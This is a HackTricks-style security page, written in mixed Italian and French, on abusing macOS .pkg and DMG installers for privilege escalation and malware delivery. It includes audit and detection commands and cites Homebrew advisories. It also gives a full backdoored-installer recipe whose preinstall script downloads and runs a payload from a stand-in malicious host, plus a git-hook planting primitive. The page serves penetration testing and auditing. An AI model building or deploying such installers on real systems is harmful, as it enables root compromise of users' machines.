# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Abuso degli installer macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Informazioni di base sui pacchetti pkg

Un **pacchetto di installazione** macOS (noto anche come file `.pkg`) è un formato di file usato da macOS per **distribuire software**. Questi file sono come una **scatola che contiene tutto ciò di cui un software** ha bisogno per installarsi ed essere eseguito correttamente.

Il file del pacchetto è un archivio che contiene una **gerarchia di file e directory da installare sul computer di destinazione** . Può anche includere **script** per eseguire operazioni prima e dopo l'installazione, come configurare file di configurazione o rimuovere le versioni precedenti del software.

### <span class="translation-source-anchor" id="package-structure"></span>Struttura del pacchetto

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**: personalizzazioni (titolo, testo di benvenuto…) e controlli di script/installazione
- **PackageInfo (xml)**: informazioni, requisiti di installazione, posizione di installazione, percorsi degli script da eseguire
- **Bill of materials (bom)**: elenco dei file da installare, aggiornare o rimuovere, con i relativi permessi
- **Payload (archivio CPIO compresso con gzip)**: file da installare nella posizione `install-location` specificata in PackageInfo
- **Scripts (archivio CPIO compresso con gzip)**: script da eseguire prima e dopo l'installazione e altre risorse, estratti in una directory temporanea per essere eseguiti.

### <span class="translation-source-anchor" id="decompress"></span>Decompressione

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Per visualizzare il contenuto dell'installer senza decomprimerlo manualmente, puoi anche usare lo strumento gratuito [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/).

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Scorciatoie per l'analisi statica

Se l'obiettivo è l'analisi, cerca di **evitare di aprire prima il pacchetto con `Installer.app`**. Alcuni pacchetti possono eseguire codice non appena Installer li apre (ad esempio tramite `system.run()` o plug-in di Installer), quindi l'estrazione offline è in genere il punto di partenza più sicuro.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Informazioni di base sui file DMG

I file DMG, o immagini disco Apple, sono un formato di file usato da macOS di Apple per le immagini disco. Un file DMG è essenzialmente un'**immagine disco montabile** (contiene un proprio file system) che contiene dati grezzi a blocchi, generalmente compressi e talvolta crittografati. Quando apri un file DMG, macOS lo **monta come se fosse un disco fisico**, consentendoti di accedere al suo contenuto.

> [!CAUTION]
> Nota: gli installer **`.dmg`** supportano **un gran numero di formati** ; in passato, alcuni di essi, contenenti vulnerabilità, sono stati sfruttati per ottenere l'**esecuzione di codice nel kernel**.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Struttura dell'immagine disco

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

La gerarchia di un file DMG può variare in base al contenuto. Tuttavia, per i DMG che contengono applicazioni, la struttura è solitamente la seguente:

- Livello superiore: è la radice dell'immagine disco. Spesso contiene l'applicazione e, talvolta, un collegamento alla cartella Applicazioni.
  - Applicazione (.app): è l'applicazione vera e propria. In macOS, un'applicazione è in genere un pacchetto che contiene molti file e cartelle distinti che la compongono.
  - Collegamento ad Applicazioni: è un collegamento rapido alla cartella Applicazioni di macOS. Serve a semplificare l'installazione dell'applicazione. Puoi trascinare il file .app su questo collegamento per installare l'app.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Escalation de privilèges par détournement de paquets

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Exécution depuis des répertoires publics

Se uno script di pre- o post-installazione esegue un file come **`/var/tmp/Installerutil`** e un aggressore può sostituire quel file, può elevare i propri privilegi quando il programma di installazione lo esegue. Les conférences et démonstrations citées présentent des variantes de ce modèle non sécurisé utilisant des scripts externes.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Questa è una [funzione pubblica](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg) che diversi programmi di installazione e aggiornamento chiameranno per **eseguire qualcosa come root**. Cette fonction accepte en paramètre le **chemin** du **fichier** à **exécuter** , mais si un attaquant pouvait **modifier** ce fichier, il pourrait **détourner** son exécution avec les privilèges root afin d’**élever ses privilèges**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Pour en savoir plus, consultez cette conférence : [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Détournement de l’environnement et du shebang

Le vulnerabilità moderne di PackageKit hanno dimostrato che gli script del programma di installazione vengono spesso eseguiti come **codice root attendibile** , pur mantenendo nelle vicinanze un contesto controllato dall’aggressore. Quando verifichi i pacchetti dei fornitori, presta particolare attenzione a:

- Les interpréteurs de commandes tels que `#!/bin/zsh` / `#!/bin/bash`
- Les appels tels que `sudo -u $USER`, `launchctl asuser` ou toute logique qui fait confiance à `$USER`, `$HOME`, `PATH`, `TMPDIR` ou aux chemins relatifs
- Interpreti non shell che potrebbero caricare file di inizializzazione o librerie controllati dall’utente

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Per la vulnerabilità dell’ambiente root di PackageKit del 2024 (ereditarietà di `~/.zshenv` / `~/.bash*` durante installazioni avviate dall’utente), consulta [la pagina generica sull’elevazione dei privilegi in macOS](../macos-privilege-escalation.md). Se il pacchetto è **firmato da Apple**, lo stesso bug dello script può diventare **rilevante per SIP/TCC** perché `system_installd` potrebbe avere `com.apple.rootless.install.heritable`; consultez [la page sur SIP](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Entrées avec état et rappels implicites

Non limitare la verifica ai casi evidenti di command injection. Uno `preinstall`/`postinstall` eseguito come root può oltrepassare un confine di fiducia ogni volta che utilizza **stato esistente prima dell’installazione**: file prevedibili in `/tmp` o `/var/tmp`, un albero di installazione esistente scrivibile dall’utente, file di configurazione, metadati del repository o un nome utente passato successivamente a `chown`.<sup>[[9]](#references)[[10]](#references)</sup>

Deux failles récentes des programmes d’installation de Homebrew illustrent des variantes réutilisables :

- **Proprietà scelta dall’aggressore:** una sostituzione dell’utente del pacchetto veniva letta dal percorso prevedibile `/var/tmp/.homebrew_pkg_user.plist` senza verificarne proprietario, modalità, ACL, stato dei collegamenti simbolici o provenienza. Un utente con privilegi limitati poteva selezionare il proprio account e un successivo `postinstall` eseguito come root ne avrebbe trasferito ricorsivamente la proprietà dell’albero Homebrew e della cache. Il s’agissait d’une faille d’attribution de privilèges, et non d’une injection dans le shell.<sup>[[9]](#references)</sup>
- **Callback degli strumenti da un albero esistente:** un `postinstall` eseguito come root ha lanciato `git checkout` all’interno di un’installazione che era intenzionalmente scrivibile dal suo utente normale. Piantare un eseguibile `.git/hooks/post-checkout` ha quindi trasformato un successivo aggiornamento del pacchetto tramite GUI/MDM in un’esecuzione di codice come root. Nel percorso Intel, la fusione della directory `.git` inclusa nel pacchetto con il repository esistente ha preservato anche gli hook aggiunti dall’aggressore.<sup>[[10]](#references)</sup>

La seconda primitiva è facile da riprodurre durante un test autorizzato; l’attivazione avviene solo quando il programma di installazione privilegiato vulnerabile esegue successivamente un’operazione Git in grado di attivare un hook.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Espandete i pacchetti annidati e mappate ogni origine controllata dall’aggressore a una destinazione privilegiata. Oltre all’esecuzione diretta, cercate parser, modifiche della proprietà e strumenti con meccanismi di plug-in/hook.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Per rafforzare la sicurezza, spostate gli input privilegiati in una directory di staging di proprietà di root e convalidate ogni percorso immediatamente prima dell’uso (file regolare, proprietario/modalità previsti, nessuna ACL non sicura e nessun attraversamento di collegamenti simbolici). Evitate di modificare ricorsivamente la proprietà partendo da un’identità non attendibile. Quando Git deve operare su un albero preesistente, disattivate esplicitamente i callback (ad esempio, `git -c core.hooksPath=/dev/null ...`) oppure sostituite atomicamente i metadati del repository prima di invocare Git.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Esecuzione tramite montaggio

Se un programma di installazione scrive in `/tmp/fixedname/bla/bla`, è possibile **creare un mount** su `/tmp/fixedname` con l’opzione noowners, così da poter **modificare qualsiasi file durante l’installazione** e abusare del processo di installazione.

Un esempio è **CVE-2021-26089** , che è riuscito a **sovrascrivere uno script periodico** per ottenere l’esecuzione come root. Per ulteriori informazioni, date un’occhiata al talk: [**OBTS v4.0: "Mount(ain) of Bugs" - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>pkg come malware

### <span class="translation-source-anchor" id="empty-payload"></span>Payload vuoto

È possibile generare semplicemente un file **`.pkg`** con **script preinstall e postinstall** , senza alcun payload effettivo, a parte il malware contenuto negli script.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JavaScript nell’XML di Distribution

È possibile aggiungere tag **`<script>`** al file **XML di distribution** del pacchetto; il codice verrà eseguito e potrà **eseguire comandi** usando **`system.run`**:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

Nei pacchetti distribution, questo di solito dipende dal fatto che il file `Distribution` di primo livello consenta gli script esterni, ad esempio con `allow-external-scripts="true"`. Pertanto, esaminare solo `preinstall` / `postinstall` non basta: lo stesso **XML di Distribution** può contenere hook `installation-check` / `volume-check` e percorsi di esecuzione diretta tramite `system.run()` / `system.runOnce()`.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Programma di installazione con backdoor

Programma di installazione malevolo che usa uno script e codice JavaScript nel file dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [DEF CON 27 - Scompattare i pacchetti: uno sguardo all'interno dei pacchetti di installazione di macOS e alle vulnerabilità di sicurezza più comuni](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: "Il mondo selvaggio degli installer di macOS" - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - Scompattare i pacchetti: uno sguardo all'interno dei pacchetti di installazione di macOS](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – Red teaming su macOS: sfruttare i pacchetti di installazione](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: escalation dei privilegi tramite PackageKit di macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Abbattere SIP con pacchetti firmati da Apple](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: «Mount(ain) of Bugs» - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - Morte per mille installer su macOS: è tutto compromesso!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [L’installer di Homebrew per macOS si fida di un plist package-user controllato dall’utente](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Esecuzione di codice come root tramite hook Git in uno script postinstall di un PKG macOS](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
